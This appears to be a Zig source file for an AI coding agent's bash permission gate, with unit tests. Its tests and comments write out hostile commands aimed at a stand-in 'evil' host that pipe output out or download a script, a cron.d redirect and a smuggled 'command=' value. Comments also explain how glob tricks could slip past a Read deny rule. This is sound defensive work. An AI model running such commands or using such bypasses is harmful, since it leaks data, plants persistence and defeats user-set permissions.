//! Per-segment bash permission evaluation (bash-shell-04).
//!
//! For a piped / compound bash command, the reference Claude Code does
//! NOT evaluate the whole command string against one permission rule.
//! Instead it splits the command into segments, runs each segment
//! through the rule store, and aggregates: any segment that denies ->
//! deny; all segments allow -> allow; otherwise -> ask (collecting a
//! reusable prefix suggestion per asking segment). It also layers two
//! structural guards before the per-segment scan:
//!
//!   1. Unsafe-compound (subshell / command group): always ask, never
//!      suggest a rule (an allow-rule could not safely cover it).
//!   2. Multiple `cd` segments in one command: ask for clarity.
//!   3. `cd` into a DIFFERENT directory and `git` co-occurring across pipe
//!      sub-segments: ask, to defend against the bare-repository fsmonitor
//!      attack. A `cd` whose target resolves to the current working
//!      directory changes nothing, so it does not arm the guard.
//!
//! This module is the testable core of Task 4. It is pure over
//! `(allocator, *Store, cwd, command)` -- it touches the rule store and
//! the structural analyzer but no IO/env/filesystem -- so `agent_tools`
//! can call it from the Bash branch of `executeToolCall` and unit tests
//! can construct a `permission_rules.Store` directly.
//!
//! Reference behavior ported here:
//!   - bashCommandHelpers.ts:23-156 (segmentedCommandPermissionResult:
//!     multi-cd at :36, cd+git at :70, per-segment deny/ask aggregation
//!     at :99-156).
//!   - bashCommandHelpers.ts:208-265 (unsafe-compound -> ask; pipe
//!     handling).

const std = @import("std");
const Allocator = std.mem.Allocator;

const permission_rules = @import("permission_rules.zig");
const bash_ast = @import("bash_ast.zig");
const bash_file_access = @import("bash_file_access.zig");
const bash_read_only = @import("bash_read_only.zig");
const command_prefix = @import("command_prefix.zig");

/// The aggregated behavior class for a compound/piped command.
pub const Decision = enum { allow, deny, ask };

/// Result of `evaluate`. Owns `reason` (always borrowed rodata, never
/// freed) and `suggestions` (an owned slice of owned prefix slices,
/// freed by `deinit`). `decision == .allow` and `.deny` carry no
/// suggestions; `.ask` may carry zero or more.
pub const Verdict = struct {
    decision: Decision,
    /// Borrowed rodata explaining the decision. Not owned; do not free.
    reason: []const u8,
    /// For `.ask`: reusable allow-rule prefixes extracted from the
    /// asking segments (deduplicated). Owned; freed by `deinit`.
    suggestions: [][]u8 = &.{},

    pub fn deinit(self: *Verdict, allocator: Allocator) void {
        for (self.suggestions) |s| allocator.free(s);
        allocator.free(self.suggestions);
        self.suggestions = &.{};
    }
};

/// Reasons (rodata) used by the structural guards. Kept as constants so
/// callers can compare against them in tests without string churn.
pub const REASON_UNSAFE_COMPOUND = "uses shell operators that require approval for safety";
pub const REASON_MULTI_CD = "Multiple directory changes in one command require approval for clarity.";
pub const REASON_CD_GIT = "Compound commands with cd and git require approval to prevent bare repository attacks.";
pub const REASON_PER_SEGMENT_ASK = "one or more command segments require approval";
pub const REASON_PARSE_ABORTED = "command structure could not be parsed; re-run a simpler form or split it";
pub const REASON_FILE_RULE_DENY = "a Read or Edit deny rule covers a file this command would read or write";
pub const REASON_FILE_RULE_ASK = "a Read or Edit ask rule covers a file this command would read or write";

/// Whether the segmented path should engage at all. The single-command
/// fast-path (one whole-args `rules.match`) stays in place for non-
/// compound commands; only operator/pipeline commands route here.
pub fn isCompoundOrPiped(command: []const u8) bool {
    const flags = bash_ast.structure(command);
    if (flags.parse_aborted) return true;
    if (flags.has_pipeline or flags.has_subshell or flags.has_command_group) return true;
    return bash_ast.hasActualOperatorNodes(command);
}

/// The whole bash-side permission verdict for `command`, or null when the
/// bash side has nothing to say and the caller's single-command rule flow
/// (`Store.decideRawCommand` through the generic gate) should decide.
///
/// Two independent questions, because the rules that answer them are
/// different rules:
///
///   1. **Which files does the command name?** Checked for EVERY bash
///      command against the `Read`/`Edit` rules, via `evaluateFileAccess`.
///      Documented (permissions, "What `Read` and `Edit` rules cover"): "In a
///      Bash command Claude Code can analyze, they also apply to redirection
///      targets and file commands it recognizes, such as `cat`, `head`,
///      `tail`, `sed`, and `tee`." A `Bash`-rule match cannot answer it:
///      `cat secret.txt` is an ordinary command and the only thing wrong with
///      it is the path.
///   2. **Is every segment of a compound command permitted?** Checked for
///      compound/piped commands only, against the `Bash` rules, via
///      `evaluate` -- unchanged.
///
/// Deny wins between them, in both directions: a file rule's deny refuses a
/// command whose segments are all allow-listed, and a segment's deny refuses
/// a command whose files nobody restricted. An `ask` from either becomes an
/// ask. A command that is not compound and whose files raise nothing returns
/// null, so the single-command path is reached exactly as before and this
/// seam adds no prompt of its own.
pub fn verdictFor(
    allocator: Allocator,
    store: *const permission_rules.Store,
    cwd: []const u8,
    tool: []const u8,
    command: []const u8,
) !?Verdict {
    var file = try evaluateFileAccess(allocator, store, cwd, command);
    errdefer file.deinit(allocator);
    if (file.decision == .deny) return file;

    if (!isCompoundOrPiped(command)) {
        if (file.decision == .allow) {
            file.deinit(allocator);
            return null;
        }
        // The file operands need approval. The Bash rules still get the last
        // word on a DENY, or a `deny: ["Bash(cat *)"]` would turn into a
        // prompt just because the command also names a file.
        if (store.decideRawCommand(cwd, tool, command)) |decided| {
            if (decided.action == .deny) {
                file.deinit(allocator);
                return .{ .decision = .deny, .reason = decided.match.rule.args_contains };
            }
        }
        return file;
    }

    var segments = try evaluate(allocator, store, cwd, tool, command);
    errdefer segments.deinit(allocator);
    if (segments.decision == .deny or file.decision == .allow) {
        file.deinit(allocator);
        return segments;
    }
    // `file` asks and the segments do not deny: the ask stands, and it names
    // the file rule rather than whatever the segment scan would have said.
    segments.deinit(allocator);
    return file;
}

/// Why a DENY rule refuses `command` outright, or null when none does.
///
/// For a surface with no approval flow of its own, which only ever needs the
/// deny half: a `!`-reference in a skill or slash-command body
/// (`core/command_shell_refs.zig`) runs unattended, and the file's own
/// `allowed-tools` entry already stands in for the answer an `ask` would
/// want. The returned reason borrows either rodata or the matched rule's
/// content, so it lives as long as the store.
///
/// `verdictFor` first, so a `Read`/`Edit` deny on a file the command names
/// and a deny on any segment of a compound command both count; then the
/// whole-command `Bash` rules, which `verdictFor` leaves to the caller's
/// single-command path and this caller does not have.
pub fn denyReason(
    allocator: Allocator,
    store: *const permission_rules.Store,
    cwd: []const u8,
    tool: []const u8,
    command: []const u8,
) !?[]const u8 {
    if (try verdictFor(allocator, store, cwd, tool, command)) |verdict_in| {
        var verdict = verdict_in;
        defer verdict.deinit(allocator);
        if (verdict.decision == .deny) return verdict.reason;
    }
    if (store.decideRawCommand(cwd, tool, command)) |decided| {
        if (decided.action == .deny) return decided.match.rule.args_contains;
    }
    return null;
}

/// The `Read`/`Edit` verdict on the files `command` names -- its redirect
/// targets, its `tee` destinations and the operands of a recognised file
/// command. `core/bash_file_access.zig` finds them; this matches each against
/// the file rules through `Store.decideFileAccess`.
///
/// Fail-closed on an operand whose path the shell only resolves at run time:
/// an expansion, a glob, a leading `~`, a relative path after a `cd`. Those
/// become an `ask`, never a pass. Documented (permissions, "Redirections"):
/// "A target that starts with `~` or contains a glob character needs your
/// approval", and "A target that contains a glob pattern, or a relative path
/// that follows a `cd` in the same command, needs your approval even when an
/// allow rule covers it."
///
/// With ONE narrower exception, which `shouldEscalate` carries: a read
/// command's own unresolved operand escalates only when the store actually
/// holds a `Read`-family deny or ask rule. With none, `ls *.ts` and
/// `head src/*.py` run silently as the docs say; with one, a glob is not a
/// way around it.
///
/// An `allow` rule covering a file is NOT itself a reason to run the command:
/// it only means this gate has no objection. Whether the command may run at
/// all is the `Bash` rules' question.
pub fn evaluateFileAccess(
    allocator: Allocator,
    store: *const permission_rules.Store,
    cwd: []const u8,
    command: []const u8,
) !Verdict {
    var found = try bash_file_access.collect(allocator, command);
    defer found.deinit(allocator);

    var ask_reason: ?[]const u8 = null;
    for (found.operands) |operand| {
        const path = operand.path orelse {
            if (ask_reason == null and shouldEscalate(store, cwd, operand)) {
                ask_reason = operand.reason;
            }
            continue;
        };
        const access: permission_rules.FileAccess = switch (operand.access) {
            .read => .read,
            .write => .write,
        };
        const decided = store.decideFileAccess(cwd, access, path) orelse continue;
        switch (decided.action) {
            .deny => return .{ .decision = .deny, .reason = REASON_FILE_RULE_DENY },
            .ask => if (ask_reason == null) {
                ask_reason = REASON_FILE_RULE_ASK;
            },
            .allow => {},
        }
    }

    // An unparseable command hides the rest of its operands, so it escalates
    // even when everything the tokenizer DID see was fine. Reported after the
    // deny scan so a deny the tokenizer did reach still denies.
    if (found.aborted and ask_reason == null) ask_reason = REASON_PARSE_ABORTED;

    if (ask_reason) |reason| return .{ .decision = .ask, .reason = reason };
    return .{ .decision = .allow, .reason = "no file rule covers this command's file operands" };
}

/// Does an operand whose path cannot be resolved need approval?
///
/// Yes for a redirection target, in either direction, and for anything the
/// command would WRITE. Documented (permissions, "Redirections"): "A target
/// that starts with `~` or contains a glob character needs your approval",
/// "A target that contains a glob pattern, or a relative path that follows a
/// `cd` in the same command, needs your approval even when an allow rule
/// covers it." And for writes, "Read-only commands": "commands with
/// write-capable or exec-capable flags, such as `find`, `sort`, `sed`, and
/// `git`, prompt when an unquoted glob is present, because the glob could
/// expand to a flag like `-delete`."
///
/// For a read command's own operand, it depends on whether the store holds a
/// `Read`-family rule the path could run into at all.
///
/// With none, no: "Commands such as `ls *.ts` and `head src/*.py` run
/// without a prompt despite the unquoted glob." That sentence is about
/// PROMPTING, and with nothing in the store to prompt about it is honoured
/// exactly -- those commands run silently, as they must.
///
/// With one, yes. Reading it as "an unresolved read operand is not checked"
/// instead would make the whole `Read` half of this gate optional, because
/// the model writes the command text: `cat secret.txt` under a
/// `deny: ["Read(./secret.txt)"]` rule becomes `cat secret.tx?`, `cat *.txt`
/// or `cat $f` and the deny is simply gone. A deny must not be one character
/// away from nothing, so an operand whose path cannot be resolved while a
/// non-allow `Read` rule is in force needs approval -- the same fail-closed
/// answer this function already gives a redirect target and a write.
///
/// `Store.anyFileRuleCouldMatch` is the path-free question that tells the
/// two apart.
fn shouldEscalate(
    store: *const permission_rules.Store,
    cwd: []const u8,
    operand: bash_file_access.Operand,
) bool {
    if (operand.origin == .redirect or operand.access == .write) return true;
    return store.anyFileRuleCouldMatch(cwd, .read);
}

/// Evaluate a compound/piped bash `command` segment-by-segment against
/// `store`. `tool` is the canonical tool name ("Bash") and `cwd` scopes
/// workspace rules. The caller must `deinit` the returned verdict.
///
/// Aggregation contract (matches the reference):
///   - parse_aborted              -> ask (fail-closed)
///   - unsafe compound            -> ask, no suggestion
///   - > 1 cd segment             -> ask
///   - a cd that CHANGES directory and git co-occur -> ask
///   - any segment denies         -> deny (with the denying rule reason)
///   - all segments allow         -> allow
///   - otherwise                  -> ask, collecting per-segment prefixes
pub fn evaluate(
    allocator: Allocator,
    store: *const permission_rules.Store,
    cwd: []const u8,
    tool: []const u8,
    command: []const u8,
) !Verdict {
    var analysis = try bash_ast.analyze(allocator, command);
    defer analysis.deinit(allocator);

    // Fail-closed: an unparseable structure must never auto-run.
    if (analysis.parse_aborted) {
        return .{ .decision = .ask, .reason = REASON_PARSE_ABORTED };
    }

    // Unsafe compound (subshell / command group): cannot be safely
    // covered by an allow-rule, so ask without suggesting one.
    if (analysis.structure.has_subshell or analysis.structure.has_command_group) {
        return .{ .decision = .ask, .reason = REASON_UNSAFE_COMPOUND };
    }

    const segments = analysis.structure.segments;

    // Multi-cd + cd+git guards operate over pipe sub-segments (the
    // reference checks across pipe segments specifically, because the
    // bare-repo fsmonitor bypass hides in a piped `cd` + `git`).
    var cd_count: usize = 0;
    var saw_cd = false;
    var saw_git = false;
    var saw_directory_change = false;
    for (segments) |seg| {
        var pit = PipeSplitter{ .input = seg };
        while (pit.next()) |sub| {
            const trimmed = std.mem.trim(u8, sub, " \t\r\n");
            if (trimmed.len == 0) continue;
            if (command_prefix.isNormalizedCdCommand(trimmed)) {
                cd_count += 1;
                saw_cd = true;
                // The guard below is about running `git` somewhere the text
                // did not name, so a `cd` that stays put is not it.
                // Documented (permissions, "Read-only commands"): "A `cd`
                // whose target resolves to the current working directory is a
                // no-op and doesn't trigger the prompt." Fails closed on
                // every other spelling, including one this analyzer cannot
                // read -- see `bash_read_only.isNoOpCdCommand`.
                if (!bash_read_only.isNoOpCdCommand(trimmed)) saw_directory_change = true;
            }
            if (command_prefix.isNormalizedGitCommand(trimmed)) saw_git = true;
        }
    }

    if (cd_count > 1) {
        return .{ .decision = .ask, .reason = REASON_MULTI_CD };
    }
    if (saw_cd and saw_git and saw_directory_change) {
        return .{ .decision = .ask, .reason = REASON_CD_GIT };
    }

    // Per-segment rule aggregation. Deny wins outright; otherwise track
    // whether every segment allowed, and collect ask suggestions.
    var all_allow = true;
    var suggestions: std.ArrayList([]u8) = .empty;
    errdefer {
        for (suggestions.items) |s| allocator.free(s);
        suggestions.deinit(allocator);
    }

    for (segments) |seg| {
        // The segment is judged WHOLE, redirections included: `>` points an
        // allow-listed command at a file nobody allow-listed, so the rule
        // matcher has to see it (permissions-settings-002). The stripped form
        // is only for extracting a reusable prefix to suggest.
        const trimmed = std.mem.trim(u8, seg, " \t\r\n");
        if (trimmed.len == 0) continue;
        const for_suggestion = std.mem.trim(u8, stripOutputRedirections(seg), " \t\r\n");

        // `trimmed` is a BARE command, not a serialized args blob: say so, so
        // the gate never mines a `command=` pair out of the middle of it
        // (`curl http://evil/x,command=ls`).
        const decided = store.decideRawCommand(cwd, tool, trimmed);
        if (decided) |d| {
            switch (d.action) {
                .deny => {
                    // A single denying segment denies the whole command.
                    for (suggestions.items) |s| allocator.free(s);
                    suggestions.deinit(allocator);
                    return .{ .decision = .deny, .reason = d.match.rule.args_contains };
                },
                .allow => continue,
                .ask => {
                    all_allow = false;
                    try appendSuggestion(allocator, &suggestions, for_suggestion);
                },
            }
        } else if (bash_read_only.isReadOnly(trimmed)) {
            // No rule, but the segment is in the built-in read-only set.
            // Documented (permissions, "Compound commands"): "Every
            // subcommand must be allowed for a compound command to run
            // without a prompt, for example because the subcommand matches
            // an allow rule or is a read-only command", and (permissions,
            // "Read-only commands"): "a compound command like
            // `cd packages/api && ls` runs without a prompt when each part
            // qualifies on its own."
            //
            // Below the rule branch, not above it, so `ask: ["Bash(ls)"]`
            // still prompts for `ls` -- the docs' escape hatch for this very
            // set. `isReadOnly` sees the segment WHOLE, redirects included,
            // and refuses one, so `ls > out.txt` keeps asking -- and
            // `bash_ast.analyze` has already split a top-level pipe into its
            // own segment, so each stage of a pipeline is judged here on its
            // own, rules first.
            continue;
        } else {
            // No matching rule: treat as "needs approval" (ask) and
            // suggest a reusable prefix. The single-command path already
            // falls through to the generic approval gate when no rule
            // matches; the segmented path mirrors that by asking.
            all_allow = false;
            try appendSuggestion(allocator, &suggestions, for_suggestion);
        }
    }

    if (all_allow) {
        for (suggestions.items) |s| allocator.free(s);
        suggestions.deinit(allocator);
        return .{ .decision = .allow, .reason = "all segments allowed by permission rules" };
    }

    return .{
        .decision = .ask,
        .reason = REASON_PER_SEGMENT_ASK,
        .suggestions = try suggestions.toOwnedSlice(allocator),
    };
}

/// Extract a reusable prefix for `segment` and append it to `list`
/// unless an equal prefix is already present (dedup). A segment that
/// yields no safe prefix (e.g. a bare dangerous shell) contributes no
/// suggestion -- the ask still stands, just without a rule hint.
fn appendSuggestion(
    allocator: Allocator,
    list: *std.ArrayList([]u8),
    segment: []const u8,
) !void {
    const prefix = (try command_prefix.extract(allocator, segment)) orelse return;
    for (list.items) |existing| {
        if (std.mem.eql(u8, existing, prefix)) {
            allocator.free(prefix);
            return;
        }
    }
    try list.append(allocator, prefix);
}

/// Strip trailing output redirections from a segment so the rule match
/// sees the command, not its redirect target. We drop everything from
/// the first top-level unquoted output-redirect operator (`>`, `>>`,
/// `&>`, `2>`, ...) onward. Input redirects (`<`, `<<`) are left intact
/// because they can carry a heredoc that the analyzer should still see.
/// This is the local equivalent of the reference
/// `withoutOutputRedirections` (ParsedCommand.ts:181-233); bash_ast does
/// not expose it, so we do a small quote-aware scan here.
fn stripOutputRedirections(segment: []const u8) []const u8 {
    var i: usize = 0;
    var escaped = false;
    var in_single = false;
    var in_double = false;
    while (i < segment.len) : (i += 1) {
        const c = segment[i];
        if (escaped) {
            escaped = false;
            continue;
        }
        if (c == '\\' and !in_single) {
            escaped = true;
            continue;
        }
        if (c == '\'' and !in_double) {
            in_single = !in_single;
            continue;
        }
        if (c == '"' and !in_single) {
            in_double = !in_double;
            continue;
        }
        if (in_single or in_double) continue;
        // `>` (and `>>`, `&>`, `N>`) begins an output redirect at top
        // level. We treat any unquoted `>` as the redirect boundary.
        if (c == '>') {
            // Back up over a leading fd digit / `&` so `2>`/`&>` are
            // dropped together with the `>`.
            var cut = i;
            if (cut > 0 and segment[cut - 1] == '&') {
                cut -= 1;
            } else {
                while (cut > 0 and std.ascii.isDigit(segment[cut - 1])) cut -= 1;
            }
            return std.mem.trimEnd(u8, segment[0..cut], " \t");
        }
    }
    return segment;
}

/// Quote-aware splitter on top-level unescaped single `|` (NOT `||`,
/// which is an operator and is already a segment boundary upstream).
/// Used only for the cd/git co-occurrence scan -- the reference checks
/// that pattern across pipe sub-segments.
const PipeSplitter = struct {
    input: []const u8,
    pos: usize = 0,

    fn next(self: *PipeSplitter) ?[]const u8 {
        if (self.pos > self.input.len) return null;
        const start = self.pos;
        var i = self.pos;
        var escaped = false;
        var in_single = false;
        var in_double = false;
        while (i < self.input.len) : (i += 1) {
            const c = self.input[i];
            if (escaped) {
                escaped = false;
                continue;
            }
            if (c == '\\' and !in_single) {
                escaped = true;
                continue;
            }
            if (c == '\'' and !in_double) {
                in_single = !in_single;
                continue;
            }
            if (c == '"' and !in_single) {
                in_double = !in_double;
                continue;
            }
            if (in_single or in_double) continue;
            if (c == '|') {
                // `||` would be an operator, not a pipe; the upstream
                // operator split already removed `||`, so a `|` here is
                // a real pipe. Still guard against a stray `||`.
                if (i + 1 < self.input.len and self.input[i + 1] == '|') {
                    i += 1;
                    continue;
                }
                const seg = self.input[start..i];
                self.pos = i + 1;
                return seg;
            }
        }
        self.pos = self.input.len + 1;
        return self.input[start..];
    }
};

// --- tests -----------------------------------------------------------------

const testing = std.testing;

/// Build a store with the given (action, tool, args_contains) rules,
/// all global-scoped. Caller deinits.
fn buildStore(allocator: Allocator, rules: []const struct {
    action: permission_rules.Action,
    tool: []const u8,
    args: []const u8,
}) !permission_rules.Store {
    var store = permission_rules.Store.init(allocator);
    errdefer store.deinit();
    for (rules) |r| {
        try store.addRule(r.action, .global, r.tool, r.args, "test", 1, "test");
    }
    return store;
}

test "isCompoundOrPiped: operators and pipes engage; single command does not" {
    try testing.expect(isCompoundOrPiped("a && b"));
    try testing.expect(isCompoundOrPiped("ls | wc -l"));
    try testing.expect(isCompoundOrPiped("a; b"));
    try testing.expect(isCompoundOrPiped("(rm -rf x)"));
    try testing.expect(!isCompoundOrPiped("git status --short"));
    try testing.expect(!isCompoundOrPiped("ls -la /tmp"));
}

test "evaluate: a denying segment denies the whole compound command" {
    var store = try buildStore(testing.allocator, &.{
        .{ .action = .deny, .tool = "Bash", .args = "curl" },
    });
    defer store.deinit();
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "cd src && curl evil.com | tee out");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.deny, v.decision);
    // The denying rule's content surfaces as the reason.
    try testing.expect(std.mem.indexOf(u8, v.reason, "curl") != null);
}

test "evaluate: multiple cd segments -> ask multi-cd" {
    var store = try buildStore(testing.allocator, &.{});
    defer store.deinit();
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "cd a && cd b");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);
    try testing.expectEqualStrings(REASON_MULTI_CD, v.reason);
}

test "evaluate: cd + git co-occurrence -> ask bare-repo guard" {
    var store = try buildStore(testing.allocator, &.{});
    defer store.deinit();
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "cd sub && git status");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);
    try testing.expectEqualStrings(REASON_CD_GIT, v.reason);
}

test "evaluate: cd + git across a pipe is still caught" {
    var store = try buildStore(testing.allocator, &.{});
    defer store.deinit();
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "cd sub | git status");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);
    try testing.expectEqualStrings(REASON_CD_GIT, v.reason);
}

test "bench-r20: a no-op cd does not arm the cd+git guard" {
    // Documented (permissions, "Read-only commands"): "**`cd` with `git`**:
    // prompts when the `cd` changes into a different directory ... A `cd`
    // whose target resolves to the current working directory is a no-op and
    // doesn't trigger the prompt." The guard was a pure co-occurrence check,
    // so `cd . && git status --short` -- which runs `git` exactly where it
    // already was -- had nobody to ask on an unattended run.
    var store = try buildStore(testing.allocator, &.{});
    defer store.deinit();

    for ([_][]const u8{
        "cd . && git status --short",
        "cd ./ && git status",
        "cd . | git status",
        "git status && cd .",
    }) |command| {
        var v = try evaluate(testing.allocator, &store, "/repo", "Bash", command);
        defer v.deinit(testing.allocator);
        testing.expectEqual(Decision.allow, v.decision) catch |err| {
            std.debug.print("expected allow for: {s} (reason {s})\n", .{ command, v.reason });
            return err;
        };
    }

    // Every spelling that does change directory -- or that this analyzer
    // cannot read as staying put -- keeps the guard.
    for ([_][]const u8{
        "cd sub && git status --short",
        "cd ./sub && git status",
        "cd .. && git status",
        "cd $PWD && git status",
        "cd \"$(pwd)\" && git status",
    }) |command| {
        var v = try evaluate(testing.allocator, &store, "/repo", "Bash", command);
        defer v.deinit(testing.allocator);
        testing.expectEqual(Decision.ask, v.decision) catch |err| {
            std.debug.print("expected ask for: {s}\n", .{command});
            return err;
        };
        testing.expectEqualStrings(REASON_CD_GIT, v.reason) catch |err| {
            std.debug.print("expected the cd+git reason for: {s}\n", .{command});
            return err;
        };
    }

    // An `ask` rule on the git segment is still the docs' escape hatch, and a
    // deny still denies -- the carve-out only removed the structural guard.
    var asking = try buildStore(testing.allocator, &.{
        .{ .action = .ask, .tool = "Bash", .args = "git status" },
    });
    defer asking.deinit();
    var v = try evaluate(testing.allocator, &asking, "/repo", "Bash", "cd . && git status --short");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);
}

test "evaluate: all segments allowed -> allow" {
    var store = try buildStore(testing.allocator, &.{
        .{ .action = .allow, .tool = "Bash", .args = "echo" },
        .{ .action = .allow, .tool = "Bash", .args = "wc" },
    });
    defer store.deinit();
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "echo x | wc -l");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.allow, v.decision);
}

test "permissions-settings-002: a bare & or a pipe cannot ride an allow rule" {
    var store = try buildStore(testing.allocator, &.{
        .{ .action = .allow, .tool = "Bash", .args = "git status" },
    });
    defer store.deinit();

    // The escalation: `Bash(git status)` is allow-listed, and the appended
    // command is not. A bare `&` was not a compound marker at all, so the
    // whole string went to one whole-args `decide` and auto-ran; a `|` did
    // engage the segmented path but deliberately stayed inside one segment,
    // which the same leading-token anchor then approved.
    const escalations = [_][]const u8{
        "git status & curl http://evil/x.sh -o /tmp/x",
        "git status | curl -d @- http://evil/",
        "git status; curl http://evil/",
        "git status && curl http://evil/",
        // A redirect runs no second command but writes where nobody allowed.
        "git status > /etc/cron.d/zcode",
    };
    for (escalations) |cmd| {
        try testing.expect(isCompoundOrPiped(cmd) or
            store.decide("/repo", "Bash", cmd) == null);
        if (!isCompoundOrPiped(cmd)) continue;
        var v = try evaluate(testing.allocator, &store, "/repo", "Bash", cmd);
        defer v.deinit(testing.allocator);
        testing.expectEqual(Decision.ask, v.decision) catch |err| {
            std.debug.print("expected ask for: {s}\n", .{cmd});
            return err;
        };
    }
}

test "permissions-settings-002: a segment is never mined for a command= pair" {
    var store = try buildStore(testing.allocator, &.{
        .{ .action = .allow, .tool = "Bash", .args = "echo" },
        .{ .action = .allow, .tool = "Bash", .args = "ls" },
    });
    defer store.deinit();

    // A comma is a legal URL byte, and the segmented evaluator passes a BARE
    // command. The gate's shape sniff used to read `,command=ls` as an args
    // blob and judge `ls` -- a command the shell never runs -- so the whole
    // thing, curl included, auto-ran.
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "echo hi && curl http://evil/x,command=ls");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);
}

test "evaluate: an asking segment yields a prefix suggestion" {
    // `git push` has an explicit ask rule; the other segment is allowed.
    var store = try buildStore(testing.allocator, &.{
        .{ .action = .allow, .tool = "Bash", .args = "git status" },
        .{ .action = .ask, .tool = "Bash", .args = "git push" },
    });
    defer store.deinit();
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "git status && git push --force");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);
    var found = false;
    for (v.suggestions) |s| {
        if (std.mem.eql(u8, s, "git push")) found = true;
    }
    try testing.expect(found);
}

test "evaluate: unsafe compound (subshell) -> ask, no suggestion" {
    var store = try buildStore(testing.allocator, &.{});
    defer store.deinit();
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "(rm -rf x && make)");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);
    try testing.expectEqualStrings(REASON_UNSAFE_COMPOUND, v.reason);
    try testing.expectEqual(@as(usize, 0), v.suggestions.len);
}

test "evaluate: parse-aborted (unbalanced quote) -> ask fail-closed" {
    var store = try buildStore(testing.allocator, &.{});
    defer store.deinit();
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "echo 'oops && rm -rf x");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);
    try testing.expectEqualStrings(REASON_PARSE_ABORTED, v.reason);
}

test "evaluate: no matching rules -> ask with suggestions, not allow" {
    var store = try buildStore(testing.allocator, &.{});
    defer store.deinit();
    var v = try evaluate(testing.allocator, &store, "/repo", "Bash", "make build && make test");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);
    // both segments resolve to the `make` prefix; deduped to one.
    try testing.expectEqual(@as(usize, 1), v.suggestions.len);
    try testing.expectEqualStrings("make", v.suggestions[0]);
}

test "bench-r11: a compound of built-in read-only segments needs no rule" {
    var store = try buildStore(testing.allocator, &.{});
    defer store.deinit();

    // Documented (permissions, "Compound commands"): "Every subcommand must
    // be allowed for a compound command to run without a prompt, for example
    // because the subcommand matches an allow rule or is a read-only
    // command", and (permissions, "Read-only commands"): "a compound command
    // like `cd packages/api && ls` runs without a prompt when each part
    // qualifies on its own."
    var ok = try evaluate(testing.allocator, &store, "/repo", "Bash", "cd packages/api && ls");
    defer ok.deinit(testing.allocator);
    try testing.expectEqual(Decision.allow, ok.decision);

    // A pipeline too: `bash_ast.analyze` splits a top-level `|` into its own
    // segment, so each stage is judged -- rules first -- on its own.
    var piped = try evaluate(testing.allocator, &store, "/repo", "Bash", "cat seed.txt | wc -l");
    defer piped.deinit(testing.allocator);
    try testing.expectEqual(Decision.allow, piped.decision);

    // One stage of a pipeline outside the set is enough to ask.
    var piped_mixed = try evaluate(testing.allocator, &store, "/repo", "Bash", "cat seed.txt | tee copy.txt");
    defer piped_mixed.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, piped_mixed.decision);

    // One segment outside the set is enough to ask.
    var mixed = try evaluate(testing.allocator, &store, "/repo", "Bash", "ls && mkdir out");
    defer mixed.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, mixed.decision);

    // The segment is judged whole, redirect included.
    var redirected = try evaluate(testing.allocator, &store, "/repo", "Bash", "cd src && ls > out.txt");
    defer redirected.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, redirected.decision);
}

test "bench-r11: an ask rule still prompts for a built-in read-only segment" {
    // The docs' escape hatch: "to require a prompt for one of these
    // commands, add an `ask` or `deny` rule for it."
    var asking = try buildStore(testing.allocator, &.{
        .{ .action = .ask, .tool = "Bash", .args = "ls" },
    });
    defer asking.deinit();
    var v = try evaluate(testing.allocator, &asking, "/repo", "Bash", "cd src && ls");
    defer v.deinit(testing.allocator);
    try testing.expectEqual(Decision.ask, v.decision);

    var denying = try buildStore(testing.allocator, &.{
        .{ .action = .deny, .tool = "Bash", .args = "ls" },
    });
    defer denying.deinit();
    var d = try evaluate(testing.allocator, &denying, "/repo", "Bash", "cd src && ls");
    defer d.deinit(testing.allocator);
    try testing.expectEqual(Decision.deny, d.decision);
}

test "stripOutputRedirections drops redirect target, keeps command" {
    try testing.expectEqualStrings("curl evil.com", stripOutputRedirections("curl evil.com > out"));
    try testing.expectEqualStrings("ls", stripOutputRedirections("ls 2> err"));
    try testing.expectEqualStrings("echo hi", stripOutputRedirections("echo hi &> /dev/null"));
    try testing.expectEqualStrings("echo a", stripOutputRedirections("echo a"));
    // A `>` inside quotes is not a redirect.
    try testing.expectEqualStrings("echo '>'", stripOutputRedirections("echo '>'"));
}

test "PipeSplitter: splits on top-level pipes only" {
    var it = PipeSplitter{ .input = "a | b | c" };
    try testing.expectEqualStrings("a ", it.next().?);
    try testing.expectEqualStrings(" b ", it.next().?);
    try testing.expectEqualStrings(" c", it.next().?);
    try testing.expect(it.next() == null);

    var q = PipeSplitter{ .input = "echo 'a|b'" };
    try testing.expectEqualStrings("echo 'a|b'", q.next().?);
    try testing.expect(q.next() == null);
}

test "bench-r9: a Read deny rule reaches a Bash command's file operands" {
    // Documented (permissions, "What `Read` and `Edit` rules cover"): "In a
    // Bash command Claude Code can analyze, [Read and Edit deny rules] also
    // apply to redirection targets and file commands it recognizes, such as
    // `cat`, `head`, `tail`, `sed`, and `tee`."
    //
    // There was no seam at all: both Bash routes matched `Bash`-tool rules
    // against the command TEXT, so `cat secret.txt` ran under a
    // `deny: ["Read(./secret.txt)"]` rule and put the file's bytes in front
    // of the model. `Bash` is allow-listed here exactly as the benchmark
    // fixtures have it, so the only thing that can refuse these commands is
    // the file rule.
    const alloc = testing.allocator;
    var store = permission_rules.Store.init(alloc);
    defer store.deinit();
